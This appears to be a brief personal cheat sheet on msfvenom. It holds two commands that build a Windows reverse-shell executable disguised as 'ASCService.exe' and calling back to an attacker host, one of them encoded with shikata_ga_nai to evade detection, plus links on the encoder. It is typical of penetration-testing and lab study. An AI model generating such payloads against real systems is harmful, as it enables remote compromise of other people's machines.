# Cheat Sheet
https://redteamtutorials.com/2018/10/24/msfvenom-cheatsheet/

# Samples
* `msfvenom -p windows/shell_reverse_tcp LHOST=10.4.3.98 LPORT=1234 -f exe -o ASCService.exe`
* `msfvenom -p windows/shell_reverse_tcp LHOST=<attacker ip> LPORT=<attacker port> -e x86/shikata_ga_nai -f exe -o ASCService.exe`


# Others
### Shikata Ga Nai
https://security.stackexchange.com/questions/130256/what-is-shikata-ga-nai
